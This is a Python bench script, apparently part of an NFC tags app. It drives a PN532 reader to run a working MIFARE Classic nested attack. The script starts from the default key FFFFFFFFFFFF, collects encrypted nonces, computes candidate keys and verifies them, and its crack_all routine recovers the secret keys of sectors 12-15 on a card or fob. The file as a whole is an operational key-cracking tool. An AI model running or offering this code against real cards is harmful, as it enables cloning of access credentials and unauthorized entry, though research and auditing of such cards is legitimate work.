# SPDX-License-Identifier: GPL-2.0-or-later
# Part of the GPL crapto1/Crypto1 component of the tags app (see LICENSE in this
# directory). Imports crack_nested / crypto1, so it is GPL-2.0-or-later, NOT the
# MIT licence of the rest of cp0-apps. Standalone dev bench; no MIT-licensed file
# imports it. Run with: python3 tags/crack/bench_nested.py [stage]
"""On-device bench for the nested collector. Isolated from the app (no cp0/st25r
import): a minimal serial shim mirrors reader.Reader._cmd so NestedCracker runs
exactly as it will in the app. Usage: python3 bench_nested.py [stage]
  stage 1 (default): select card + first_auth(sector0, FFFFFFFFFFFF) -> verify {at}
  stage 2: + get_distances (PRNG distance calibration)
  stage 3: + nested_nonce on a target block
"""
import sys
import time

import serial

import crack_nested as cn

PORT = "/dev/ttyACM0"
BAUD = 115200
_ACK = bytes([0x00, 0x00, 0xFF, 0x00, 0xFF, 0x00])
_WAKE = bytes([0x55, 0x55] + [0x00] * 14)
_HOST = 0xD4
_PN532 = 0xD5


def _frame(data):
    n = len(data)
    lcs = (-n) & 0xFF
    dcs = (-sum(data)) & 0xFF
    return bytes([0x00, 0x00, 0xFF, n, lcs]) + bytes(data) + bytes([dcs, 0x00])


class Shim:
    """Just the serial transport NestedCracker needs: _cmd(), plus select/reset."""

    def __init__(self, port=PORT):
        self._ser = serial.Serial(port, BAUD, timeout=0.3)
        try:
            self._ser.dtr = False
            self._ser.rts = False
        except Exception:
            pass
        self._ser.write(_WAKE)
        time.sleep(0.05)
        self._cmd([0x14, 0x01, 0x00, 0x01], read=True)
        self._reset_framing()

    def _reset_framing(self):
        """Force chip-handled CRC+parity and 0 leading tx bits, so a prior run
        killed mid-raw-mode (CRC/parity disabled) cannot wedge plain selects."""
        def wmask(addr, mask, val):
            r = self._cmd([0x06, (addr >> 8) & 0xFF, addr & 0xFF])
            cur = r[0] if r else 0
            new = (val & mask) | (cur & (~mask & 0xFF))
            self._cmd([0x08, (addr >> 8) & 0xFF, addr & 0xFF, new], read=True, timeout=0.4)
        wmask(0x6302, 0x80, 0x80)   # TxMode CRC on
        wmask(0x6303, 0x80, 0x80)   # RxMode CRC on
        wmask(0x630D, 0x10, 0x00)   # ManualRCV parity on
        wmask(0x633D, 0x07, 0x00)   # BitFraming tx last bits 0

    def _cmd(self, body, read=True, timeout=1.0):
        if self._ser is None:
            return None
        try:
            self._ser.reset_input_buffer()
            self._ser.write(_frame([_HOST] + list(body)))
            end = time.time() + timeout
            buf = b""
            got_ack = False
            while time.time() < end:
                n = self._ser.in_waiting
                chunk = self._ser.read(n if n else 1)
                if chunk:
                    buf += chunk
                if not got_ack:
                    i = buf.find(_ACK)
                    if i < 0:
                        continue
                    got_ack = True
                    buf = buf[i + 6:]
                    if not read:
                        return b""
                j = buf.find(b"\x00\x00\xFF")
                if j < 0 or len(buf) < j + 5:
                    continue
                ln = buf[j + 3]
                if (ln + buf[j + 4]) & 0xFF != 0:
                    buf = buf[j + 1:]
                    continue
                frame_end = j + 5 + ln + 2
                if len(buf) < frame_end:
                    continue
                data = buf[j + 5:j + 5 + ln]
                if len(data) >= 2 and data[0] == _PN532:
                    return bytes(data[2:])
                return None
            return None
        except Exception:
            return None

    def _field_reset(self):
        self._cmd([0x32, 0x01, 0x00], read=True, timeout=0.3)
        time.sleep(0.005)
        self._cmd([0x32, 0x01, 0x01], read=True, timeout=0.3)
        time.sleep(0.005)

    def select(self, retries=2):
        for _ in range(retries + 1):
            self._field_reset()
            r = self._cmd([0x4A, 0x01, 0x00], timeout=0.5)
            if r and r[0] != 0:
                try:
                    return bytes(r[6:6 + r[5]])
                except IndexError:
                    return None
        return None


def main():
    stage = int(sys.argv[1]) if len(sys.argv) > 1 else 1
    target = int(sys.argv[2]) if len(sys.argv) > 2 else 48   # sector 12 block 48
    key = 0xFFFFFFFFFFFF
    sh = Shim()
    nc = cn.NestedCracker(sh)

    if stage == 5:
        crack_all(sh, nc)
        return

    uid_b = sh.select()
    if not uid_b or len(uid_b) < 4:
        print("no card / select failed:", uid_b)
        return
    uid = int.from_bytes(uid_b[:4], "big")
    print("card UID: %s  uid32=%08x" % (uid_b.hex(), uid))

    # stage 1: first_auth verify
    t0 = time.time()
    res = nc.first_auth(0, key, uid, cn.MC_AUTH_A)
    dt = (time.time() - t0) * 1000
    if res is None:
        print("stage1 first_auth: FAIL (no verify)  [%.0f ms]" % dt)
        nc.restore()
        return
    pcs, nt_run, nt0 = res
    print("stage1 first_auth: PASS  nt0=%08x  {at}=suc3(nt) verified  [%.0f ms]" % (nt0, dt))
    if stage < 2:
        nc.restore(); return

    # stage 2: distance calibration
    sh.select()
    t0 = time.time()
    d = nc.get_distances(0, key, uid, cn.MC_AUTH_A, probes=8, tolerance=20)
    dt = (time.time() - t0) * 1000
    if d is None:
        print("stage2 get_distances: FAIL"); nc.restore(); return
    median, tol = d
    print("stage2 get_distances: median=%d tol=%d  [%.0f ms]" % (median, tol, dt))
    if stage < 3:
        nc.restore(); return

    # stage 3: nested nonce on the target
    sh.select()
    got = nc.nested_nonce(0, key, uid, target, cn.MC_AUTH_A)
    if got is None:
        print("stage3 nested_nonce(block %d): FAIL" % target); nc.restore(); return
    nt_ref, ntenc, parity = got
    print("stage3 nested_nonce(block %d): ntenc=%08x parity=%s ntref=%08x"
          % (target, ntenc, parity, nt_ref))
    if stage < 4:
        nc.restore(); return

    # stage 4: full recovery, 2 sessions' probes -> C intersection -> verify
    tol = int(sys.argv[3]) if len(sys.argv) > 3 else 100
    sess = []
    for s in range(2):
        sh.select()
        d = nc.get_distances(0, key, uid, cn.MC_AUTH_A, probes=6, tolerance=tol)
        if d is None:
            print("  session %d: distance calib failed" % s); continue
        median, _t = d
        sh.select()
        probes = nc.collect_probes(0, key, uid, target, median, tol, cn.MC_AUTH_A)
        n = len(probes) if probes else 0
        print("  session %d: median=%d  %d valid probes" % (s, median, n))
        if probes:
            sess.append(probes)
    nc.restore()
    if len(sess) < 2:
        print("stage4: need 2 good sessions, got %d" % len(sess)); return
    t0 = time.time()
    keys = cn.solve_intersection(uid, sess[0], sess[1])
    print("stage4: intersection -> %d candidate keys  [%.1f s]" % (len(keys), time.time() - t0))
    found = None
    for kh in list(keys)[:200]:
        if verify_key(sh, target, kh, uid_b):
            found = kh; break
    if found:
        print("stage4 RECOVERED key for block %d: %s" % (target, found.upper()))
    else:
        print("stage4: no candidate verified (widen tol / retry)")


def verify_key(sh, block, keyhex, uid_b, kt=0x60):
    """Real auth of `block` with candidate key via InDataExchange. True on success."""
    if sh.select() is None:
        return False
    key = bytes.fromhex(keyhex)
    d = sh._cmd([0x40, 0x01, kt, block] + list(key) + list(uid_b[:4]))
    return d is not None and (not d or d[0] == 0x00)


def recover_target(sh, nc, uid, uid_b, target_block, known_block, known_kt, known_key, tol=100, tries=3):
    """Nested-recover one sector's key (2-session C intersection, widen on retry)."""
    for attempt in range(tries):
        sessions = []
        for _ in range(2):
            if sh.select() is None:
                continue
            d = nc.get_distances(known_block, known_key, uid, known_kt, probes=6, tolerance=tol)
            if d is None:
                nc.restore()
                print("    card not weak-PRNG: nested not applicable")
                return None
            median, _t = d
            if sh.select() is None:
                continue
            probes = nc.collect_probes(known_block, known_key, uid, target_block, median, tol, known_kt)
            if probes:
                sessions.append(probes)
        nc.restore()
        if len(sessions) < 2:
            print("    attempt %d: only %d good sessions" % (attempt, len(sessions)))
            continue
        keys = cn.solve_intersection(uid, sessions[0], sessions[1])
        print("    attempt %d (tol=%d): %d candidate keys" % (attempt, tol, len(keys)))
        for kh in list(keys)[:400]:
            for kt in (0x60, 0x61):
                if verify_key(sh, target_block, kh, uid_b, kt):
                    return kt, kh.upper()
        tol = int(tol * 1.8)
    return None


def crack_all(sh, nc):
    """Wait for a card, then crack MIFARE Classic sectors 12-15 by nested attack
    using sector 0 key A = FFFFFFFFFFFF as the known reference."""
    print("waiting for card on the reader (up to 120s)...")
    uid_b = None
    end = time.time() + 120
    while time.time() < end:
        uid_b = sh.select()
        if uid_b and len(uid_b) >= 4:
            break
        time.sleep(0.5)
    if not uid_b or len(uid_b) < 4:
        print("no card appeared"); return
    uid = int.from_bytes(uid_b[:4], "big")
    print("card UID: %s  uid32=%08x" % (uid_b.hex(), uid))

    known_key = 0xFFFFFFFFFFFF
    # confirm the known reference auths
    if not verify_key(sh, 0, "FFFFFFFFFFFF", uid_b, 0x60):
        print("sector 0 not on FFFFFFFFFFFF, need a different known key"); return
    print("known reference: sector 0 key A = FFFFFFFFFFFF  (verified)")

    found = {}            # sector -> (kt, keyhex)
    known_keys = ["FFFFFFFFFFFF"]
    for sector in (12, 13, 14, 15):
        block = sector * 4
        # fob key reuse: try keys we already found by real auth first (cheap)
        hit = None
        for kh in known_keys:
            for kt in (0x60, 0x61):
                if verify_key(sh, block, kh, uid_b, kt):
                    hit = (kt, kh); break
            if hit:
                break
        if hit:
            found[sector] = hit
            print("sector %d: key %s (type %s), reused known key" %
                  (sector, hit[1], "A" if hit[0] == 0x60 else "B"))
            continue
        print("sector %d (block %d): nested recovery..." % (sector, block))
        t0 = time.time()
        res = recover_target(sh, nc, uid, uid_b, block, 0, 0x60, known_key)
        dt = time.time() - t0
        if res:
            found[sector] = res
            if res[1] not in known_keys:
                known_keys.append(res[1])
            print("  sector %d RECOVERED: key %s (type %s)  [%.0f s]" %
                  (sector, res[1], "A" if res[0] == 0x60 else "B", dt))
        else:
            print("  sector %d: FAILED  [%.0f s]" % (sector, dt))
    print("\n=== result: %d/4 locked sectors cracked ===" % len(found))
    for s in sorted(found):
        print("  sector %2d: %s (key %s)" % (s, found[s][1], "A" if found[s][0] == 0x60 else "B"))


if __name__ == "__main__":
    main()
